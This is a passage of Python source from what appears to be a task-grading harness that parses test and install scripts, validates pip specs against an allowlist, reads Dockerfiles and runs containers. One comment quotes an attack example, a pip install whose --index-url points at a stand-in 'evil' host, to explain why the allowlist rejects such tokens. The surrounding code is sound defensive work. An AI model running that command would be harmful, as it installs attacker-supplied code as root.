                      "files pytest collects under /tests; no "
                      "selection options"}


# Pip-spec allowlist (fix round 2026-11-22, R8 F3): a bare
# package name with an optional [extras] and an optional ==/===
# version pin. Anything else — a URL, git+..., a filesystem path,
# or a pip flag's VALUE (e.g. the URL after --index-url) — is NOT
# an installable spec and must never reach `pip install` as root.
# The old parser skipped tokens starting with "-" but took the next
# token verbatim, so `uv pip install --index-url https://evil/x
# pandas` recorded the URL as a test dep and installed arbitrary
# code from it. Rejected tokens send the whole line to
# unparsed_lines, so the audit is fidelity-inconclusive instead of
# installed. Unpinned deps are still installed latest from PyPI
# (only pytest is pinned); the resolved versions are recorded by
# the executor (see chroot_runner._ensure_test_deps).
_SPEC_ALLOWLIST_RE = re.compile(
    r"^[A-Za-z0-9_.\-]+(\[[A-Za-z0-9_,.\-]+\])?"
    r"(===?[A-Za-z0-9_.*+!\-]+)?$")
_PYTEST_VERSION_RE = re.compile(r"^[A-Za-z0-9_.*+!\-]+$")

# pip-install lines in a task's install.sh (P0 fix, 2026-12-02).
# install.sh is the task's build-time setup script: the Dockerfile
# COPYs it into the image and RUNs it, so its declarations are part
# of the environment the task's tests were written against.
_INSTALL_SH_PIP_RES = (
    re.compile(r"^uv\s+pip\s+install\s+(.+)$"),
    re.compile(r"^(?:python3?\s+-m\s+)?pip3?\s+install\s+(.+)$"),
)


def _pip_spec_name(spec: str) -> str | None:
    """The normalized package name of an allowlisted pip spec
    (lower-cased, _ and - unified, extras stripped), or None when
    the spec has no leading package name."""
    m = re.match(r"^([A-Za-z0-9_.\-]+)", spec)
    if not m:
        return None
    return m.group(1).lower().replace("_", "-")


def _install_sh_declared_deps(task_dir: str) -> tuple[list[str],
                                                      list[str],
                                                      list[str]]:
    """Test dependencies declared by the task's install.sh pip
    lines (P0 fix, 2026-12-02).

    Why this exists: the derived pytest image reproduced only the
    deps declared in run-tests.sh. Tasks that declare their test
    dependencies at build time — path-tracing's install.sh runs
    `uv pip install pillow==11.2.1 numpy==2.3.1` — landed those
    packages in the build's uv project venv, which the CLI's
    system-python pytest never sees, so tests importing them died
    with ModuleNotFoundError and the oracle baseline came out
    partial (path-tracing 4/5, path-tracing-reverse 2/3 in the
    2026-12-01 P0 re-check). install.sh is executed verbatim by the
    Dockerfile build either way; this scan only lifts its pip
    declarations into the same system-python install the
    run-tests.sh declarations already get.

    Returns (specs, skipped_tokens, pytest_tokens):
    - specs: allowlist-validated specs, in file order. pytest
      tokens are NOT specs (the runner version is governed by
      run-tests.sh) and are returned separately for the record.
    - skipped_tokens: tokens that are neither flags, pytest, nor
      allowlist specs (URLs, paths, flag values). They are NEVER
      installed; they are recorded so the omission is visible in
      the audit record, not silent. Unlike run-tests.sh — which
      the CLI bypasses, so an unparseable line there makes the
      audit fidelity-inconclusive — install.sh IS executed
      verbatim by the build, so a skipped token here does not
      make the preparation unreproducible; it only means that
      token's package is not mirrored into system python.
    `uv add` lines are not parsed: they target the project venv,
    not a pip declaration.
    """
    path = os.path.join(task_dir, "install.sh")
    try:
        with open(path) as f:
            lines = f.read().splitlines()
    except OSError:
        return [], [], []
    specs: list[str] = []
    skipped: list[str] = []
    pytest_tokens: list[str] = []
    for raw in lines:
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        # A pip install may be one segment of a compound command
        # (`cd /app && uv pip install ...`); test each segment.
        for segment in re.split(r"&&|;", line):
            segment = segment.strip()
            m = None
            for rx in _INSTALL_SH_PIP_RES:
                m = rx.match(segment)
                if m:
                    break
            if not m:
                continue
            for token in m.group(1).split():
                if token.startswith("-"):
                    continue
                if (token == "pytest" or token.startswith("pytest==")
                        or token.startswith("pytest[")):
                    pytest_tokens.append(token)
                elif _SPEC_ALLOWLIST_RE.match(token):
                    specs.append(token)
                else:
                    skipped.append(token)
    return specs, skipped, pytest_tokens


def grading_preparation(task_dir: str) -> dict:
    """Parse the task's run-tests.sh into a grading-preparation
    record (Gate 1 round-3 Q6A): what the task's own grading
    procedure does BEFORE invoking pytest, so the CLI can reproduce
    it faithfully instead of bypassing it.

    Returns {"source", "pytest_version", "test_deps", "pytest_command",
    "pytest_command_equivalence", "data_generation",
    "data_generation_commands", "preparation_steps", "unparsed_lines"}.
    - pytest_version / test_deps come from the `uv pip install`
      line(s) (pytest itself is the runner version; the rest are the
      test dependencies the grader needs to import). test_deps ALSO
      includes the pip declarations of the task's install.sh (P0
      fix, 2026-12-02 — see _install_sh_declared_deps): a task may
      declare its test dependencies at build time instead of in
      run-tests.sh, and those declarations are part of the
      environment its tests were written against. record
      ["test_deps_provenance"] says which file each dep came from;
      a name already declared in run-tests.sh wins over the same
      name in install.sh (the grading procedure's own declaration
      is the fidelity target), and the superseded install.sh spec
      is recorded in record["install_sh_superseded_specs"].
      Tokens in install.sh pip lines that are not installable
      specs are recorded in record["install_sh_skipped_tokens"],
      never installed.
    - data_generation is an ORDERED LIST of {"script", "seeded",
      "randomness", "evidence", "command"} — one entry per recognized
      data-generation step, in run-tests.sh order (Gate 1 round-5
      Q6: the old singular record let the second step overwrite the
      first, so native preparation silently dropped a required step).
      data_generation_commands is the same list's commands, in
      order — the list the executor replays. Empty when the task has
      no generation step.
    - pytest_command_equivalence validates the recorded native
      pytest command against the CLI's invoked grading command
      (target + selected options, not the stored string).
    - preparation_steps is a human-readable list of the non-boilerplate
      steps, in order.
    - unparsed_lines is any executable line the parser could not
      classify — a non-empty list means the procedure cannot be fully
      reproduced and the caller must reject the task (never silently
      skip the step).
    The PWD guard block (`if [ "$PWD" = "/" ] ... fi`) is recognised
    and skipped: it is a guard, not a preparation step.
    """
    path = os.path.join(task_dir, "run-tests.sh")
    record: dict = {
        "source": "run-tests.sh",
        "pytest_version": None,
        "test_deps": [],
        "test_deps_provenance": {"run-tests.sh": [], "install.sh": []},
        "install_sh_skipped_tokens": [],
        "install_sh_superseded_specs": [],
        "pytest_command": None,
        "pytest_command_equivalence": None,
        "data_generation": [],
        "data_generation_commands": [],
        "preparation_steps": [],
        "unparsed_lines": [],
    }
    try:
        with open(path) as f:
            lines = f.read().splitlines()
    except OSError:
        record["unparsed_lines"] = ["run-tests.sh missing"]
        return record
    in_pwd_guard = False
    for raw in lines:
        line = raw.strip()
        if not line or line.startswith("#"):
            continue
        if line.startswith('if [ "$PWD"'):
            in_pwd_guard = True
            continue
        if in_pwd_guard:
            if line == "fi":
                in_pwd_guard = False
            continue
        if any(rx.match(line) for rx in _RUN_TESTS_BOILERPLATE_RES):
            continue
        m = re.match(r"^uv\s+pip\s+install\s+(.+)$", line)
        if m:
            specs = m.group(1).split()
            line_ok = True
            for spec in specs:
                if spec.startswith("pytest=="):
                    version = spec.split("==", 1)[1]
                    # Same validation as the dep allowlist, applied
                    # to the version (R8 F3): the old code took
                    # whatever followed "pytest==" verbatim.
                    if _PYTEST_VERSION_RE.match(version):
                        record["pytest_version"] = version
                    else:
                        line_ok = False
                elif spec.startswith("-"):
                    continue
                elif _SPEC_ALLOWLIST_RE.match(spec):
                    record["test_deps"].append(spec)
                    record["test_deps_provenance"][
                        "run-tests.sh"].append(spec)
                else:
                    # URL, git+..., path, or a flag's value: not an
                    # installable spec. Never installed; the line
                    # is unparsed so the audit is
                    # fidelity-inconclusive (R8 F3).
                    line_ok = False
            if not line_ok and line not in record["unparsed_lines"]:
                record["unparsed_lines"].append(line)
            record["preparation_steps"].append(
                f"install test deps: {m.group(1)}")
            continue
        m = re.match(r"^uv\s+run\s+python\s+\$TEST_DIR/(\S+)\s*$", line)
        if m:
            script = m.group(1)
            seed_state = _generator_seed_state(
                os.path.join(task_dir, "tests", script))
            # ORDERED LIST (Gate 1 round-5 Q6): every recognized
            # generation step is retained, in order. The old code
            # stored a singular record["data_generation"] dict, so
            # the second step overwrote the first and native
            # preparation silently dropped a required step.
            record["data_generation"].append({
                "script": script, "command": line, **seed_state})
            record["data_generation_commands"].append(line)
            record["preparation_steps"].append(
                f"generate data: {script} "
                f"(randomness: {seed_state['randomness']})")
            continue
        m = re.match(r"^(?:uv\s+run\s+)?pytest\b(.*)$", line)
        if m:
            record["pytest_command"] = line
            continue
        record["unparsed_lines"].append(line)
    # P0 fix (2026-12-02): merge the test dependencies the task
    # declares at build time in install.sh. Name-keyed dedup: a
    # name already declared (run-tests.sh first, then earlier
    # install.sh lines) wins; the later spec is recorded as
    # superseded, never installed twice with a conflicting pin.
    ish_specs, ish_skipped, _ish_pytest = _install_sh_declared_deps(
        task_dir)
    if ish_specs or ish_skipped:
        declared_names = {
            _pip_spec_name(s) for s in record["test_deps"]}
        for spec in ish_specs:
            name = _pip_spec_name(spec)
            if name is not None and name in declared_names:
                record["install_sh_superseded_specs"].append(spec)
                continue
            record["test_deps"].append(spec)
            record["test_deps_provenance"]["install.sh"].append(spec)
            if name is not None:
                declared_names.add(name)
        record["install_sh_skipped_tokens"] = ish_skipped
        added = record["test_deps_provenance"]["install.sh"]
        if added:
            record["preparation_steps"].append(
                f"install test deps (install.sh): {' '.join(added)}")
    record["pytest_command_equivalence"] = pytest_command_equivalence(
        record["pytest_command"], task_dir)
    return record


def base_probe_result(setup_cmd: str) -> dict:
    """The full probe-result dict with every key defaulted, so no
    return path in either backend can silently drop a field the
    checks or the report depend on (failures, stub stage codes,
    inventory, artifact hashes — Gate 1 re-run Q2/Q6/Q7). Callers
    fill in the fields their branch establishes."""
    return {
        "setup_cmd": setup_cmd, "setup_returncode": None,
        "setup_status": "unknown", "setup_log": "",
        "setup_stage_returncodes": [], "setup_failed_stage": None,
        "returncode": None, "status": "infra_error",
        "collection_status": "not_attempted", "verdicts": {},
        "test_ids": [], "summary": run_summary({}),
        "failures": {},
        "stub_truncated": None, "stub_changed_files": [],
        "stub_snapshot_changed_files": [],
        "stub_snapshot_mismatch": False,
        "stub_oracle_rc": None, "stub_mutation_rc": None,
        "stub_kind": None,
        "variant_applied": None, "variant_changed_files": [],
        "variant_fallback_files": [], "variant_family": None,
        "variant_mutation_rc": None,
        "variant_snapshot_changed_files": [],
        "variant_snapshot_mismatch": False,
        "metadata_changed_dirs": [], "metadata_invalidated": None,
        "metadata_oracle_rc": None, "metadata_mutation_rc": None,
        "metadata_getfacl_rc": None,
        "state_validated": False, "unexpected_present": [],
        "inventory_mismatch": {"missing": [], "unexpected": []},
        "collect_only_inventory": None, "collect_only_log": "",
        "artifact_hashes": None, "artifact_digest": None,
        "environment_fingerprint": None,
        "grading_mode": None, "native_preparation": None,
        "log": "",
    }


def _is_skipped_path(path: str, prefixes: tuple[str, ...]) -> bool:
    """Path-component-aware prefix test: "/usr" must not match
    "/usrname/x" (Gate 1 Q7)."""
    return any(path == p or path.startswith(p + "/") for p in prefixes)


_PROXY_VARS = ("http_proxy", "https_proxy", "no_proxy",
                "HTTP_PROXY", "HTTPS_PROXY", "NO_PROXY")


def _proxy_env_args() -> list[str]:
    """`-e VAR` flags (name only, no value) for proxy vars set in this
    process's environment. Docker takes the value from the client env, so
    the credential never appears on the command line or in any log.
    Direct internet is blocked on this VM; everything goes through the
    egress proxy, so containers need these to reach apt/pip at build and
    test time."""
    args: list[str] = []
    for var in _PROXY_VARS:
        if var in os.environ:
            args += ["-e", var]
    return args


def build_image(task_dir: str, image_tag: str, timeout_s: int = 1200) -> str:
    """Build the task's Docker image. Returns the full build log.

    NOTE: no --build-arg is passed here. Docker's builder automatically
    forwards the client's proxy env vars (http_proxy/https_proxy/no_proxy,
    upper- and lowercase) as predefined build args, so RUN steps get
    network through the egress proxy without the credential ever appearing
    on the command line."""
    if not docker_available():
        raise RunnerError("docker binary not found on PATH; cannot build task image")
    cmd = ["docker", "build", "--network", "host", "-t", image_tag, task_dir]
    try:
        proc = subprocess.run(
            cmd, capture_output=True, text=True, timeout=timeout_s
        )
    except subprocess.TimeoutExpired:
        raise RunnerError(f"docker build timed out after {timeout_s}s: {' '.join(cmd)}")
    log = proc.stdout + proc.stderr
    if proc.returncode != 0:
        raise RunnerError(
            f"docker build failed (exit {proc.returncode}): {' '.join(cmd)}\n{log[-4000:]}"
        )
    return log


# COPY flags that take a value, in either `--flag=value` or
# `--flag value` form (Dockerfile reference). A bare flag in this
# set consumes the following token as its value; any other bare
# `--flag` is a boolean flag (e.g. --link) and consumes nothing.
_COPY_VALUE_FLAGS = frozenset({"--chown", "--from", "--chmod"})

# Unparsed COPY instructions from the most recent
# dockerfile_copy_dest_dirs() call (Gate 1 wave 16 / Fix 2, Q5):
# each entry is the raw COPY args string that could not be parsed
# (malformed JSON form, unparseable shell form, or fewer than two
# operands). A COPY listed here contributed NOTHING to the returned
# dest dirs — a silently wrong destination is worse than a missing
# one. The CWD policy record (ggate._record_cwd_policy) can surface
# this list; it is reset on every dockerfile_copy_dest_dirs() call.
# (Module-level rather than a changed return type so the existing
# list[str] callers and tests keep working.)
LAST_DOCKERFILE_COPY_UNPARSED: list[str] = []


def parse_copy_args(args: str) -> tuple[list[str], list[str], str] | None:
    """Parse a COPY instruction's args into (flags, sources, dest).

    Flags are the leading `--name[=value]` tokens (a bare --chown /
    --from / --chmod also consumes the following token as its
    value). The remaining operands are either JSON-array form — the
    rest starts with `[` and parses as a JSON list of >= 2 strings,
    the last of which is the destination — or shell form, split with
    shlex (any `--...` token among the shell operands is treated as
    a flag, as before). Returns None when the args are unparsable:
    shlex fails, the JSON form is malformed (not a list, fewer than
    2 elements, non-string elements, trailing junk), or fewer than
    2 operands remain. Callers must treat None as "unparsed" and
    fail closed — never guess a destination from a half-parsed
    instruction (Gate 1 wave 16 / Fix 2, Q5: shlex on
    `COPY ["a", "/app/"]` produced the bogus dest `/app/]`).
    A shell-form operand whose name merely contains `[` (e.g.
    `file[1].txt`) is NOT JSON: JSON form is recognised only when
    the post-flag remainder starts with `[` AND parses as a JSON
    list of strings. Conversely a remainder that starts with `[`
    but does not parse as such a list is malformed JSON, not shell
    form — Docker rejects it too — so it is unparsed, never
    shlex-fallbacked into a wrong destination.
    """
    rest = args.strip()
    flags: list[str] = []
    flag_re = re.compile(
        r"--[A-Za-z0-9_][A-Za-z0-9_-]*"
        r"(?:=(?:\"[^\"]*\"|'[^']*'|[^\s]*))?")
    while rest.startswith("--"):
        m = flag_re.match(rest)
        if m is None:
            return None
        token = m.group(0)
        flags.append(token)
        rest = rest[m.end():].lstrip()
        if "=" not in token:
            name = token.split()[0]
            if name in _COPY_VALUE_FLAGS:
                # `--flag value`: consume one value token.
                vm = re.match(
                    r"(?:\"[^\"]*\"|'[^']*'|[^\s]+)", rest)
                if vm is None:
                    return None
                flags.append(vm.group(0))
                rest = rest[vm.end():].lstrip()
    if rest.startswith("["):
        try:
            parsed = json.loads(rest)
        except (ValueError, TypeError):
            return None
        if (not isinstance(parsed, list) or len(parsed) < 2
                or not all(isinstance(x, str) for x in parsed)):
            return None
        return flags, parsed[:-1], parsed[-1]
    try:
        tokens = shlex.split(rest)
    except ValueError:
        return None
    flags.extend(t for t in tokens if t.startswith("--"))
    operands = [t for t in tokens if not t.startswith("--")]
    if len(operands) < 2:
        return None
    return flags, operands[:-1], operands[-1]


def dockerfile_copy_dest_dirs(task_dir: str,
                              initial_workdir: str = "/") -> list[str]:
    """COPY destination directories parsed from the task Dockerfile
    (Gate 1 wave 15 / Fix 3): the directory each COPY instruction's
    files land in, in Dockerfile order, deduplicated. Relative dests
    resolve against the WORKDIR in effect at that COPY (tracked the
    same way the chroot builder tracks it: initial_workdir first —
    the base image's WORKDIR, usually /app — then each WORKDIR
    instruction, relative WORKDIRs resolved against the current
    one). The default "/" preserves the old behaviour for callers
    that do not know the base WORKDIR (Docker backend, whose image
    record does not carry it); the chroot backend passes the base
    image's WORKDIR so a `COPY ./` under WORKDIR /app records /app,
    not / (Gate 1 wave 17).

    Dest rule (Dockerfile text only — no built image is consulted):
    - dest ends with "/" or the COPY has multiple sources: the dest
      itself is the directory.
    - single source, bare dest: a dest whose final component looks
      like a filename (contains "." and is not "." or "..") is a
      file path, so its parent is the directory; an extensionless
      bare dest is treated as a directory (the task author's intent
      in the observed tasks, e.g. `COPY trunc.db /app` -> /app).
    JSON-array form (`COPY ["src", "dest"]`, optionally after COPY
    flags such as --chown/--from) is decoded as JSON (Gate 1 wave 16
    / Fix 2, Q5). A COPY that cannot be parsed contributes NOTHING
    and is recorded in LAST_DOCKERFILE_COPY_UNPARSED instead of a
    guessed destination. Best-effort: an unreadable or unparsable
    Dockerfile yields []. Used by both backends' image records
    (cwd_policy task_data_dirs).
    """
    LAST_DOCKERFILE_COPY_UNPARSED.clear()
    try:
        with open(os.path.join(task_dir, "Dockerfile")) as f:
            raw = f.readlines()
    except OSError:
        return []
    try:
        logical: list[str] = []
        buf = ""
        for line in raw:
            stripped = line.rstrip("\n")
            if stripped.rstrip().endswith("\\"):
                buf += stripped.rstrip()[:-1] + " "
                continue
            buf += stripped
            logical.append(buf)
            buf = ""
        if buf:
            logical.append(buf)
        workdir = initial_workdir
        out: list[str] = []

        def _resolve(dest: str) -> str:
            if dest.startswith("/"):
                return os.path.normpath(dest)
            return os.path.normpath(os.path.join(workdir, dest))

        for line in logical:
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            parts = s.split(None, 1)
            instr = parts[0].upper()
            args = parts[1] if len(parts) > 1 else ""
            if instr == "WORKDIR":
                wd = args.strip()
                if not wd or "$" in wd:
                    continue
                workdir = (wd if wd.startswith("/")
                           else os.path.normpath(os.path.join(workdir, wd)))
            elif instr == "COPY":
                parsed = parse_copy_args(args)
                if parsed is None:
                    # Unparsable COPY: record it visibly and skip it
                    # rather than inventing a destination (Q5).
                    LAST_DOCKERFILE_COPY_UNPARSED.append(args)
                    continue
                _flags, srcs, dest = parsed
                dest_abs = _resolve(dest)
                if dest.endswith("/") or len(srcs) > 1:
                    dest_dir = dest_abs
                else:
                    base = os.path.basename(dest_abs)
                    if "." in base and base not in (".", ".."):
                        dest_dir = os.path.dirname(dest_abs) or "/"
                    else:
                        dest_dir = dest_abs
                if dest_dir not in out:
                    out.append(dest_dir)
        return out
    except Exception:  # noqa: BLE001 - record, don't fail
        return []


def dockerfile_effective_workdir(task_dir: str,
                                initial_workdir: str = "/") -> str | None:
    """The task Dockerfile's effective WORKDIR (last WORKDIR wins),
    resolved from initial_workdir (the base image's WORKDIR) the
    same way the chroot builder resolves it (Gate 1 wave 17): an
    absolute WORKDIR replaces the current one, a relative WORKDIR
    joins onto it. Returns None when the effective WORKDIR cannot
    be established statically: an unreadable/unparsable Dockerfile,
    an empty WORKDIR, or a $-form WORKDIR (an env-var reference the
    static replay cannot expand — the builder expands it against
    the live ENV, so a None here means "unverifiable", never a
    guessed value). Used by the cwd_policy cross-check: the probe
    CWD must equal this value, or the affected checks fail closed.
    """
    try:
        with open(os.path.join(task_dir, "Dockerfile")) as f:
            raw = f.readlines()
    except OSError:
        return None
    try:
        logical: list[str] = []
        buf = ""
        for line in raw:
            stripped = line.rstrip("\n")
            if stripped.rstrip().endswith("\\"):
                buf += stripped.rstrip()[:-1] + " "
                continue
            buf += stripped
            logical.append(buf)
            buf = ""
        if buf:
            logical.append(buf)
        workdir = initial_workdir
        for line in logical:
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            parts = s.split(None, 1)
            if parts[0].upper() != "WORKDIR":
                continue
            wd = (parts[1] if len(parts) > 1 else "").strip()
            if not wd or "$" in wd:
                return None
            workdir = (wd if wd.startswith("/")
                       else os.path.normpath(os.path.join(workdir, wd)))
        return workdir
    except Exception:  # noqa: BLE001 - record, don't fail
        return None


def image_record(image_tag: str, task_dir: str) -> dict:
    """Best-effort environment record for a Docker-built image.

    The chroot backend records the full environment (base-rootfs
    identity, applied Dockerfile instructions, workdir, env, Python and
    pytest versions, test-file hashes). For Docker, `docker image
    inspect` supplies workdir/env where available; the record says so
    explicitly. Returns a dict; never raises (a missing record is
    recorded as missing, not fatal).
    """
    rec: dict = {"backend": "docker", "image_tag": image_tag}
    try:
        proc = subprocess.run(
            ["docker", "image", "inspect", image_tag],
            capture_output=True, text=True, timeout=60,
        )
        if proc.returncode == 0:
            import json as _json
            info = _json.loads(proc.stdout)[0]
            cfg = info.get("Config", {})
            rec["workdir"] = cfg.get("WorkingDir") or "/"
            rec["env"] = cfg.get("Env") or []
            rec["image_id"] = info.get("Id")
    except Exception as exc:  # noqa: BLE001 - record, don't fail
        rec["inspect_error"] = str(exc)[:300]
    rec["task_data_dirs"] = dockerfile_copy_dest_dirs(task_dir)
    rec["test_file_hashes"] = _test_file_hashes(task_dir)
    return rec


def _test_file_hashes(task_dir: str) -> dict[str, str]:
    """sha256 of each tests/*.py file (host side)."""
    import hashlib
    out: dict[str, str] = {}
    tests_dir = os.path.join(task_dir, "tests")
    if os.path.isdir(tests_dir):
        for name in sorted(os.listdir(tests_dir)):
            if not name.endswith(".py"):
                continue
            path = os.path.join(tests_dir, name)
            try:
                h = hashlib.sha256()
                with open(path, "rb") as f:
                    for chunk in iter(lambda: f.read(1 << 20), b""):
                        h.update(chunk)
                out[f"tests/{name}"] = h.hexdigest()
            except OSError:
                out[f"tests/{name}"] = "unreadable"
    return out


def _docker_run(
    image_tag: str,
    task_dir: str,
    inner_cmd: str,
    timeout_s: int,
    container_name: str | None = None,
) -> tuple[int, str]:
    """Run one fresh container. Returns (returncode, combined output).

    Mounts the task dir read-only at /ggate-task and its tests read-only
    at /tests (shadowing any baked-in copy with the identical files).
    The container is removed afterwards unless a name is given (used by
    the stub probe, which needs `docker diff` after the run). On
    timeout the container is force-removed, which terminates its
    processes (Gate 1 Q6-E: a client timeout alone does not kill the
    container's processes).
    """
    name = container_name or f"ggate-run-{uuid.uuid4().hex[:12]}"
    cmd = ["docker", "run", "--name", name]    # This VM's dockerd runs with --iptables=false --bridge=none (the
    # restricted kernel cannot create bridge/NAT interfaces), so containers
    # get host networking explicitly. Without this, build RUN steps and
    # test runs would have no network at all.
    cmd += ["--network", "host"]
    cmd += _proxy_env_args()
    cmd += [
        "-e", "TEST_DIR=/tests",
        "-v", f"{os.path.abspath(task_dir)}:/ggate-task:ro",
        "-v", f"{os.path.abspath(task_dir)}/tests:/tests:ro",
        image_tag,
        "bash", "-c", inner_cmd,
    ]
    # Wave 15 / Fix 1 defense in depth: the inner command is one
    # argv element; an over-long one (e.g. a joined expect-absent
    # precheck or stub mutation for a 1,500-file touched list)
    # fails closed here as RunnerError instead of a bare OSError
    # from subprocess. The Docker backend is untested on this VM,
    # so this is a guard, not a rework of the backend.
    _check_argv_lengths(cmd, f"docker run {image_tag}")
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout_s)
        rc, output = proc.returncode, proc.stdout + proc.stderr
    except subprocess.TimeoutExpired:
        subprocess.run(["docker", "rm", "-f", name], capture_output=True,
                       timeout=60)
        return -1, f"TIMEOUT after {timeout_s}s: {' '.join(cmd)}"
    finally:
        if not container_name:
            subprocess.run(["docker", "rm", "-f", name], capture_output=True,
                           timeout=60)
    return rc, output


def _shell_quote(s: str) -> str:
    return "'" + s.replace("'", "'\\''") + "'"


def _parse_stub_markers(setup_output: str) -> tuple[int | None, list[str]]:
    """Parse the stub probe's markers from the setup-stage output.

    GGATE_STUB_TRUNCATED=<n> — number of files whose content actually
    changed (non-empty before, empty after). GGATE_STUB_CHANGED:<path>
    — one line per changed file. A missing or malformed TRUNCATED
    marker returns None (an INVALID probe, never a pass — Gate 1 Q7).
    Wave 15: the chroot stub mutation runs in byte-bounded chunks,
    one stage per chunk, and EACH chunk echoes its own
    GGATE_STUB_TRUNCATED=<n>; the total is the SUM over all markers
    (a single-marker output — the old shape and the Docker backend —
    sums to its one value, so this is backward compatible).
    Wave 16 (Gate 1 Q2 caveat): the setup output concatenates the
    oracle stage's stdout with the mutation stages' output, so a
    task solution could print marker-like strings during the oracle
    stage and inflate the count. The oracle stage ends with its
    GGATE_ORACLE_RC=<n> echo and no solution code runs after it —
    only the mutation stages — so only markers AFTER the last
    GGATE_ORACLE_RC line are counted. With no oracle marker present
    (unit-test-shaped input, or a setup with no oracle stage) the
    whole output is parsed, as before. The final accounting still
    rejects any count/file mismatch, so this is defense in depth,
    not the sole guard.
    """
    oracle_marks = list(re.finditer(r"GGATE_ORACLE_RC=\d+", setup_output))
    tail = (setup_output[oracle_marks[-1].end():]
            if oracle_marks else setup_output)
    matches = re.findall(r"GGATE_STUB_TRUNCATED=(\d+)", tail)
    truncated = sum(int(m) for m in matches) if matches else None
    changed = re.findall(r"^GGATE_STUB_CHANGED:(.+)$", tail,
                         re.MULTILINE)
    return truncated, [c.strip() for c in changed]


def _parse_stub_stage_markers(setup_output: str) -> tuple[int | None, int | None]:
    """Parse the stub probe's checked-stage exit codes (Gate 1 re-run
    Q7): GGATE_ORACLE_RC=<n> (the oracle stage, captured before any
    truncation) and GGATE_MUTATION_RC=<n> (the truncation stage).
    Either may be None when the probe never reached that stage."""
    def _rc(name: str) -> int | None:
        m = re.search(rf"{name}=(\d+)", setup_output)
        return int(m.group(1)) if m else None
    return _rc("GGATE_ORACLE_RC"), _rc("GGATE_MUTATION_RC")


def _parse_variant_markers(setup_output: str) -> tuple[
        int | None, list[str], list[str], int | None]:
    """Parse the variant probe's markers from the setup-stage
    output (variant pass, 2026-12-03; mirrors _parse_stub_markers):
    GGATE_VARIANT_APPLIED=<n> (files whose content actually
    changed — summed across the byte-bounded mutation stages,
    one echo per stage), GGATE_VARIANT_CHANGED:<path> (one line
    per changed file), GGATE_VARIANT_FALLBACK:<path> (one line
    per file mutated via the whitespace fallback), and
    GGATE_VARIANT_RC=<n> (the mutation stages' checked exit
    code: the first nonzero value wins, else the last value,
    else None when the probe never reached a mutation stage).
    A missing or malformed APPLIED marker returns None (an
    INVALID probe, never a pass). As in _parse_stub_markers,
    only markers after the last GGATE_ORACLE_RC line count —
    no solution code runs after the oracle stage, so a task
    solution cannot inflate the count by printing marker-like
    strings during its own stage."""
    oracle_marks = list(re.finditer(r"GGATE_ORACLE_RC=\d+", setup_output))
    tail = (setup_output[oracle_marks[-1].end():]
            if oracle_marks else setup_output)
    matches = re.findall(r"GGATE_VARIANT_APPLIED=(\d+)", tail)
    applied = sum(int(m) for m in matches) if matches else None
    changed = re.findall(r"^GGATE_VARIANT_CHANGED:(.+)$", tail,
                         re.MULTILINE)
    fallback = re.findall(r"^GGATE_VARIANT_FALLBACK:(.+)$", tail,
                          re.MULTILINE)
    rcs = [int(m) for m in re.findall(r"GGATE_VARIANT_RC=(\d+)", tail)]
    mutation_rc = None
    if rcs:
        mutation_rc = next((v for v in rcs if v != 0), rcs[-1])
    return (applied, [c.strip() for c in changed],
            [c.strip() for c in fallback], mutation_rc)


def _parse_meta_markers(setup_output: str) -> dict:
    """Parse the metadata stub probe's markers (Gate 1 re-run Q7):
    GGATE_META_ORACLE_RC / GGATE_META_MUTATION_RC (checked stages),
    GGATE_META_GETFACL_RC (0 = every getfacl read succeeded, 1 = a
    read failed; Gate 1 round-3 Q7B — a failed read must never be
    reported as a verified invalidation), GGATE_META_CHANGED:<dir>
    lines, GGATE_META_CHANGED=<n>, and GGATE_META_INVALIDATED=0/1
    (1 only when every changed directory's after-getfacl shows no
    extended/default ACL entries)."""
    def _rc(name: str) -> int | None:
        m = re.search(rf"{name}=(\d+)", setup_output)
        return int(m.group(1)) if m else None
    changed = re.findall(r"^GGATE_META_CHANGED:(.+)$", setup_output,
                         re.MULTILINE)
    inv = _rc("GGATE_META_INVALIDATED")
    return {
        "metadata_oracle_rc": _rc("GGATE_META_ORACLE_RC"),
        "metadata_mutation_rc": _rc("GGATE_META_MUTATION_RC"),
        "metadata_getfacl_rc": _rc("GGATE_META_GETFACL_RC"),
        "metadata_changed_dirs": [c.strip() for c in changed],
        "metadata_invalidated": (inv == 1) if inv is not None else None,
    }


def _parse_absent_check(setup_output: str) -> list[str]:
    """Paths the expect-absent pre-check found present (should be none
    for a valid no-op state)."""
    return re.findall(r"^GGATE_UNEXPECTED_PRESENT:(.+)$", setup_output,
                      re.MULTILINE)


def run_pytest(image_tag: str, task_dir: str, setup_cmd: str,
               timeout_s: int, expect_absent: list[str] | None = None,
               grading_mode: str = "native",
               data_generation_commands: list[str] | None = None) -> dict:
    """Run the grader (pytest on /tests) after a SEPARATE, CHECKED
    setup stage.

    Stage 1 (setup): the expect-absent pre-check, then setup_cmd. Its
    exit code is captured in a GGATE_SETUP_RC marker; if it is nonzero,
    pytest NEVER runs and the result is setup_failed.
    Stage 2 (pytest): `python3 -m pytest /tests -v --junitxml=...`,
    classified by classify_pytest_run into a distinct run state.
    Returns a probe result dict (see module docstring). The JUnit file
    is copied out of the (kept, named) container to a temporary host
    path before removal — `docker cp ... -` returns a TAR archive,
    not plain XML, and decoding it directly as XML is incorrect
    (Gate 1 re-run Q6-E). The returned dict carries the JUnit
    failures dictionary, the stub stage exit codes, and the
    inventory check against the test files' expected ids.

    Execution modes (Gate 1 round-4 Q6B): grading_mode "native"
    replays the task's declared grader preparation (the ordered list
    of data-generation commands, when the task has any) before
    pytest; "frozen" does not, testing determinism on equivalent
    inputs. The native preparation replay is implemented in the
    CHROOT backend only. This Docker backend is UNTESTED on this VM,
    and a native-mode probe on a data-regenerating task would
    silently run frozen — so it raises RunnerError instead of
    running (fail closed). Frozen mode, and native mode on a task
    with no data-generation commands, are identical here and proceed.
    """
    if grading_mode not in ("native", "frozen"):
        raise ValueError(
            f"unknown grading_mode {grading_mode!r} (want 'native' or "
            "'frozen')")
    if grading_mode == "native" and data_generation_commands:
        raise RunnerError(
            "native grading preparation is not implemented for the "
            "Docker backend (data-generation commands "
            f"{data_generation_commands!r} would be skipped); use the "
            "chroot backend, which replays them per probe in order")
    import tempfile
    name = f"ggate-probe-{uuid.uuid4().hex[:12]}"
    precheck = ""
    if expect_absent:
        checks = " ".join(
            f"[ -e {_shell_quote(p)} ] && "
